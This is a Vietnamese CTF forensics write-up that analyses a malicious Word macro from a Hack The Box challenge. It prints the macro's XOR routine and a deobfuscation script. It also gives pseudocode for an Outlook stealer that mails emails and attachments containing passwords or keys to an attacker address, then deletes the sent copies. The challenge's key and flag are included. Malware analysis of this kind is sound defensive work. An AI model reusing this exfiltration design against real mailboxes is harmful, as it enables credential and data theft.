---
title: "One Of Us"
description: "During a recent red team engagement one of our servers got compromised. Upon completion the red team should have deleted any malicious artifact or persistence..."
pubDate: 2026-05-27
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Medium"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "Medium"
cover: "/images/covers/htb.jpg"
---

### 1. Analysis
* **Given:** một file docm tên `invisible_shield.docm` và một file text `mail.txt`
* **Description:** Trong một đợt red team gần đây, một trong các server của chúng tôi đã bị xâm nhập. Sau khi kết thúc, đội red team đáng lẽ phải xóa toàn bộ artifact độc hại và cơ chế persistence đã dùng trong dự án. Tuy nhiên các kỹ sư của chúng tôi vẫn phát hiện còn sót lại khá nhiều thứ. Do đó chúng tôi tin rằng vẫn còn những cơ chế khác đang hoạt động. Bạn có thể phát hiện ra chúng không?
* **Hints:**   
    * Không có gợi ý

### 2. Investigation
Đầu tiên mình dùng `cat` để xem nội dung file text, nhưng nội dung email trông như đã bị mã hóa:

![](/images/posts/one-of-us/pic1.png)

```text
From: Austin <taustin@whschool.com> 
To: dph@whschool.com 
Subject: Outlook Exfiltration Data from User: taustin


*twGsy*#p7XY8CT4N3RpGq5xDzL7EMHW|F02fGjYTWhdk3JYn2nntOcU56fnU0YD4prneoaPxbsNIcMgcwsFFGWifg7tNNkohHj9nZRTWJDg/BcnUpTuKynaTtMg9fnOnhjYmg++Q6pklR9Zt0s2vzVu2FMJxO+xBaQrONSPvPg5sd2qRtAkrCa4ikKuKwg38QA7v+wseZRrx37P2sIiellwVcWFMRQCZtlE6bdN14JKmXn+GeXFIP51KHOCR3qd34NgzcGuLySbH9ZGzldLZWagnIcAFKTP9
```

Artifact duy nhất còn lại là tài liệu Word, đầu tiên mình chạy `oleid` xem có macro nào trong file không:

![](/images/posts/one-of-us/pic2.png)

Rõ ràng file này có chứa VBA Macro, nên mình chạy `olevba` để phân tích:

![](/images/posts/one-of-us/pic3.png)

![](/images/posts/one-of-us/pic4.png)

![](/images/posts/one-of-us/pic5.png)

![](/images/posts/one-of-us/pic6.png)

Mình thấy nhiều thuộc tính đáng chú ý như `.To`, `.CC`, `.BCC`, `.Subject`, `.Send`, `Attachment`, đây đều là các thành phần của một email. Như ảnh trên, hầu hết các biến này đều gọi hàm `nkalPYSrDkoirG()` để lấy giá trị:

```vb
Private Function nkalPYSrDkoirG(JOaTlVhEgWePay As Variant, VkjJlLFzskbVY As Integer)
Dim fvPLOtDYqRXxu As String
Dim PjJHmvDBocr() As Byte
PjJHmvDBocr = ovLKcDvvuvaxVc(ActiveDocument.Variables("gtrxGyKtbDzUEDng"))
fvPLOtDYqRXxu = ""
For KLMydQnxMZSOX = LBound(JOaTlVhEgWePay) To UBound(JOaTlVhEgWePay)
fvPLOtDYqRXxu = fvPLOtDYqRXxu & Chr(PjJHmvDBocr(KLMydQnxMZSOX + VkjJlLFzskbVY) Xor JOaTlVhEgWePay(KLMydQnxMZSOX))
Next
nkalPYSrDkoirG = fvPLOtDYqRXxu
End Function
```
* Cách hàm này hoạt động:
    * Input: Nhận một mảng/variant `JOaTlVhEgWePay` và một số nguyên `VkjJlLFzskbVY` làm chỉ số bắt đầu
    * Thực hiện giải mã bitwise XOR bằng cách duyệt mảng đầu vào và XOR từng phần tử với một mảng byte trích từ biến ẩn trong Word Document là `gtrxGyKtbDzUEDng`
    * Output: một chuỗi đã deobfuscate

Vì file `.docm` thực chất là một file nén, ta có thể dùng `unzip` để giải nén nó.

Tiếp theo mình chạy `strings` kết hợp `grep` để lấy nội dung của `gtrxGyKtbDzUEDng`:

```bash
strings * | grep -R "gtrxGyKtbDzUEDng"
```

![](/images/posts/one-of-us/pic7.png)

Chuỗi base64 tìm được là:

```text
eNS7GlezU9snp3ciGjUJ9HD0eo5arrhaNii/Jgh7Rq38gvvpitv8AHreIuCHDbXhLd1BlLceamykizs8G02DzoP5bZm0PWZkL80S8MfgzZKkTAWqU3oSdton381J023oFIgmK5mEI4c+F85DAOx+mOkrnEbqMaOzJ4EQ4lSM2LfCgqS7AXQDbwipi5KrDBRkfKO8Me3+6MQ5g/XK6b6e2W5HvaCGoWDe6P2crp90G3GTh0kAemmwX1OOhX1IaAeKe8GbBiyp++2WTalzSf1vCviI5a+jcyRw26L8DP6i4urW+YP902QZa43DZ6A+d8Zh438OogAeuuBaNXUgPEgPQpQaca+NDHco7sYPzmI4Fb1XJU9SS1xGw1gU06x8vZ2w6u8oqnQN/xxTvGjxXUV+X9fnxUGQsg64B85ekF+DPeJD/92LHqrK2wVSVYgHGqvwKY/Yshfu9t2fl74o7KDTFATUJa1AHmy9zsNuZPvvwbwG9iD1cHFJLnLemhWN+6vMoQiO/xUIYMWKGQk2D8+RiSvhlptUw2195E3e7K40WnXNLSyAMvW+ngfplr9T23xyapsNo8gz/MOdw0KWMB868kW9kAGQ5IXWPHGaE7H8hWB3t+1K5H861yr7u5BgZIUby3VU0gKV8EH2c0Gl7rCa6sFbiTtCXmV3r1A+Fm3vBMCG19X2YPN62VpHhRMobsfSEl5TezlLWYVA/HNP6G5VX8+sxdTdQOyk84SGtm8I5Ss6kL4bs/+zw/VdcaXr8IZSa5rsmSgRC4+mLHhPSBTZODowjHPJOZK++rnkqLWQTzIRiiRZZVXeSoVEIGSla44WBR7x2xJABJrRzCxKUg+ryslthKXjteBuF9JZZovMADo9uRVgtu7XYVahg9ujIR310KWMMKlr+rzsLAvvlMLPHGVrG8LDoHrbURxqjPlU3a5OppL'jZIRKGTHO353w8HNR/ly3P3Nw==
```

Sau khi có chuỗi mã hóa đó, mình viết một script Python để tự động tìm tất cả lời gọi hàm `nkalPYSrDkoirG` và giải mã ra chuỗi thật:

```python
import base64
import re

doc_variable_b64 = "eNS7GlezU9snp3ciGjUJ9HD0eo5arrhaNii/Jgh7Rq38gvvpitv8AHreIuCHDbXhLd1BlLceamykizs8G02DzoP5bZm0PWZkL80S8MfgzZKkTAWqU3oSdton381J023oFIgmK5mEI4c+F85DAOx+mOkrnEbqMaOzJ4EQ4lSM2LfCgqS7AXQDbwipi5KrDBRkfKO8Me3+6MQ5g/XK6b6e2W5HvaCGoWDe6P2crp90G3GTh0kAemmwX1OOhX1IaAeKe8GbBiyp++2WTalzSf1vCviI5a+jcyRw26L8DP6i4urW+YP902QZa43DZ6A+d8Zh438OogAeuuBaNXUgPEgPQpQaca+NDHco7sYPzmI4Fb1XJU9SS1xGw1gU06x8vZ2w6u8oqnQN/xxTvGjxXUV+X9fnxUGQsg64B85ekF+DPeJD/92LHqrK2wVSVYgHGqvwKY/Yshfu9t2fl74o7KDTFATUJa1AHmy9zsNuZPvvwbwG9iD1cHFJLnLemhWN+6vMoQiO/xUIYMWKGQk2D8+RiSvhlptUw2195E3e7K40WnXNLSyAMvW+ngfplr9T23xyapsNo8gz/MOdw0KWMB868kW9kAGQ5IXWPHGaE7H8hWB3t+1K5H861yr7u5BgZIUby3VU0gKV8EH2c0Gl7rCa6sFbiTtCXmV3r1A+Fm3vBMCG19X2YPN62VpHhRMobsfSEl5TezlLWYVA/HNP6G5VX8+sxdTdQOyk84SGtm8I5Ss6kL4bs/+zw/VdcaXr8IZSa5rsmSgRC4+mLHhPSBTZODowjHPJOZK++rnkqLWQTzIRiiRZZVXeSoVEIGSla44WBR7x2xJABJrRzCxKUg+ryslthKXjteBuF9JZZovMADo9uRVgtu7XYVahg9ujIR310KWMMKlr+rzsLAvvlMLPHGVrG8LDoHrbURxqjPlU3a5OppL'jZIRKGTHO353w8HNR/ly3P3Nw=="
decoded_bytes = base64.b64decode(doc_variable_b64)

def decrypt_vba_string(xor_array, offset):
    res = ""
    for i in range(len(xor_array)):
        idx = i + offset
        if idx < len(decoded_bytes):
            res += chr(decoded_bytes[idx] ^ xor_array[i])
    return res

def extract_full_vba_calls(text):
    results = []
    search_str = "nkalPYSrDkoirG("
    start_idx = 0
    
    while True:
        idx = text.find(search_str, start_idx)
        if idx == -1:
            break
            
        paren_count = 0
        content_start = idx + len(search_str)
        content_end = -1
        
        for i in range(content_start, len(text)):
            c = text[i]
            if c == '(': paren_count += 1
            elif c == ')':
                if paren_count == 0:
                    content_end = i
                    break
                paren_count -= 1
                
        if content_end != -1:
            full_call = text[idx:content_end+1]
            inner_content = text[content_start:content_end]
            results.append((full_call, inner_content))
            start_idx = content_end
        else:
            start_idx = idx + len(search_str)
            
    return results

def deobfuscate_vba(file_path):
    print(f"[+] Reading: {file_path}")
    with open(file_path, "r", encoding="utf-8") as f:
        vba_code = f.read()

    clean_code = re.sub(r'_\s*\n', '', vba_code)
    
    calls = extract_full_vba_calls(clean_code)
    print(f"[+] Cleaning ...\n")

    for full_call, inner_content in calls:
        arg = inner_content.strip()
        if not arg.startswith("Array("):
            continue
            
        paren_count = 0
        array_end = -1
        for i in range(6, len(arg)):
            if arg[i] == '(': paren_count += 1
            elif arg[i] == ')':
                if paren_count == 0:
                    array_end = i
                    break
                paren_count -= 1
        
        if array_end != -1:
            array_content = arg[6:array_end].replace("Xor", "^")
            offset_content = arg[array_end+1:].strip()
            if offset_content.startswith(','):
                offset_content = offset_content[1:].strip()
            offset_content = offset_content.replace("Xor", "^")
            
            try:
                offset_val = eval(offset_content)
                arr_val = eval(f"[{array_content}]")
                
                decrypted_str = decrypt_vba_string(arr_val, offset_val)
                
                escaped_str = decrypted_str.replace('"', '""')
                clean_code = clean_code.replace(full_call, f'"{escaped_str}"')
            except Exception as e:
                pass

    output_file = "deobfuscated_vba.txt"
    with open(output_file, "w", encoding="utf-8") as f:
        f.write(clean_code)
        
    print(f"[+] Saving output to: {output_file}")

if __name__ == "__main__":
    deobfuscate_vba("vba.txt")
```

Sau khi chạy script, mình thu được VBA macro đã giải mã, viết lại dưới dạng pseudocode như sau:

```vb
'CONFIG & CONSTANTS
EXFIL_EMAIL = "dph@whschool.com"
AES_KEY = "8xppg2oX68Bo6koL7hwSeC8bCEWvk540"

TARGET_KEYWORDS = ["password", "passwd", "creds", "credential", "credit card", "social security number"]
TARGET_EXTENSIONS = ["pgp", "asc", "pem", "pub", "gpg", "gpg-key", "mp3", "mp4", "mov", "xlsx", "xlsm", "xlsb", "csv", "doc", "docx", "docm", "exe", "zip", "sql", "db", "bak", "pdf"]


'MAIN EXECUTION
FUNCTION Main_Malware_Execution():
    ' 1. Connect to victim's Outlook
    OutlookApp = CreateObject("Outlook.Application")
    InboxFolder = OutlookApp.GetNamespace("MAPI").GetDefaultFolder(Inbox)
    
    ' 2. Look for emails in the most recent 112 days
    TargetEmails = GetEmailsByDate(From = Today - 112_days, To = Today)
    
    ' 3. Look for sensitive information
    FOR EACH Email IN TargetEmails:
        
        IF Email.Body OR Email.Subject CONTAINS ANY TARGET_KEYWORDS:
            Exfiltrate_Email_Text(Email.Subject, Email.Body)
        
        IF Email.Attachments.Count > 0:
            FOR EACH Attachment IN Email.Attachments:
                IF Attachment.Extension IN TARGET_EXTENSIONS OR Attachment.FileName CONTAINS ANY TARGET_KEYWORDS:
                    Exfiltrate_Attachment(Email)


'EXFILTRATION
FUNCTION Exfiltrate_Email_Text(Subject, Body):
    ' Encrypt data before exfiltration
    DataToSteal = Subject + Body
    Random_IV = Generate_Random_String(length=32)
    
    Encrypted_Data = AES256_Encrypt(
        Data = DataToSteal, 
        Key = AES_KEY, 
        IV = Random_IV
    )
    
    Final_Payload = Random_IV + "|" + Base64Encode(Encrypted_Data)
    
    ' Send a new email to attackers
    NewEmail = CreateNewEmail()
    NewEmail.To = EXFIL_EMAIL
    NewEmail.Subject = "Outlook Exfiltration Data from User: " + GetSystemEnvironmentVariable("username")
    NewEmail.Body = Final_Payload
    
    NewEmail.DeleteAfterSubmit = True ' Delete information in Sent
    NewEmail.Send()


FUNCTION Exfiltrate_Attachment(TargetEmail):
    ' Forward emails' attachments to attackers
    ForwardEmail = TargetEmail.Forward()
    ForwardEmail.To = EXFIL_EMAIL
    ForwardEmail.Subject = "Outlook Exfiltration Attachment from User: " + GetSystemEnvironmentVariable("username")
    
    ForwardEmail.DeleteAfterSubmit = True ' Delete information in Sent
    ForwardEmail.Send()
```

Cách hoạt động của malware này:
1. Mục tiêu: Malware nhắm trực tiếp vào ứng dụng Microsoft Outlook của nạn nhân thông qua các COM object.
2. Thu thập dữ liệu: Nó quét Inbox của người dùng để tìm các từ khóa nhạy cảm (như password, thẻ tín dụng, SSN) và các tệp đính kèm quan trọng như tài liệu, database và khóa mã hóa (`.zip`, `.sql`, `.pgp`, `.pem`).
3. Mã hóa: Nội dung email đánh cắp được mã hóa bằng thuật toán Rijndael-256 với key tĩnh hardcode là `8xppg2oX68Bo6koL7hwSeC8bCEWvk540`. Một `iv` dài 32 ký tự được tạo ngẫu nhiên và ghép trước ciphertext dạng Base64, ngăn cách bởi dấu `|`.
4. Exfiltration: Dữ liệu và tệp đính kèm thu thập được sẽ được âm thầm gửi qua email tới địa chỉ của attacker `dph@whschool.com`. Để xóa dấu vết, macro dùng `DeleteAfterSubmit = True`.

Vì ngay từ đầu ta đã có `mail.txt`, giờ chỉ cần decrypt nội dung của nó:

```ps1
$prefix = "*twGsy*#p7XY8CT4N3RpGq5xDzL7EMHW"

$ctB64 = "F02fGjYTWhdk3JYn2nntOcU56fnU0YD4prneoaPxbsNIcMgcwsFFGWifg7tNNkohHj9nZRTWJDg/BcnUpTuKynaTtMg9fnOnhjYmg++Q6pklR9Zt0s2vzVu2FMJxO+xBaQrONSPvPg5sd2qRtAkrCa4ikKuKwg38QA7v+wseZRrx37P2sIiellwVcWFMRQCZtlE6bdN14JKmXn+GeXFIP51KHOCR3qd34NgzcGuLySbH9ZGzldLZWagnIcAFKTP9"

$keyText = "8xppg2oX68Bo6koL7hwSeC8bCEWvk540"

$key = [System.Text.Encoding]::UTF8.GetBytes($keyText)
$iv = [System.Text.Encoding]::UTF8.GetBytes($prefix)
$ct = [Convert]::FromBase64String($ctB64)

$r = New-Object System.Security.Cryptography.RijndaelManaged
$r.KeySize = 256
$r.BlockSize = 256
$r.Mode = [System.Security.Cryptography.CipherMode]::CBC
$r.Padding = [System.Security.Cryptography.PaddingMode]::Zeros

$r.Key = $key
$r.IV = $iv

$decryptor = $r.CreateDecryptor()
$pt = $decryptor.TransformFinalBlock($ct, 0, $ct.Length)

[System.Text.Encoding]::UTF8.GetString($pt)
```

![](/images/posts/one-of-us/pic8.png)

### 3. Solution
1. **Kết quả:** Flag là `HTB{th3s3_sp3lls_4r3_t00_d4ng3r0us}`
